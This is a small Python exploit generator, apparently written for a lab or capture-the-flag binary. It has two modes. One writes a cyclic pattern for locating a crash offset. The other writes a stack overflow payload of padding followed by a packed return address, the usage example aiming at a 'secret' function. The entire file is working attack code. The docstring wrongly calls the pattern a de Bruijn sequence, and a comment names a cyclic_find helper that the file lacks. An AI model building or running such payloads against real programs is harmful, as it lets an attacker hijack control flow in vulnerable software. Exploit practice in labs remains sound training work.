import sys, struct, subprocess, re

def cyclic(n):
    """Generate a de Bruijn sequence to find the exact crash offset."""
    pattern = b""
    for i in range(n):
        a = i % 26
        b = (i // 26) % 26
        c = (i // 676) % 26
        pattern += bytes([ord('A') + a, ord('a') + b, ord('A') + c, ord('a') + (a + b + c) % 26])
    return pattern[:n]

# Step 1: emit cyclic pattern to find offset
# Run: python3 gen.py pattern > overflow.txt
# Then run the binary and inspect the crash PC / check cyclic_find
if len(sys.argv) > 1 and sys.argv[1] == "pattern":
    sys.stdout.buffer.write(cyclic(128))
    sys.exit(0)

# Step 2: emit real payload
# Usage: python3 gen.py <secret_addr_hex> <offset>
# e.g.:  python3 gen.py 0x100003af8 40
if len(sys.argv) < 3:
    print("Usage:", file=sys.stderr)
    print("  python3 gen.py pattern             -> write cyclic pattern", file=sys.stderr)
    print("  python3 gen.py <addr> <offset>     -> write exploit payload", file=sys.stderr)
    sys.exit(1)

addr   = int(sys.argv[1], 16)
offset = int(sys.argv[2])
payload = b'A' * offset + struct.pack('<Q', addr)
sys.stdout.buffer.write(payload)
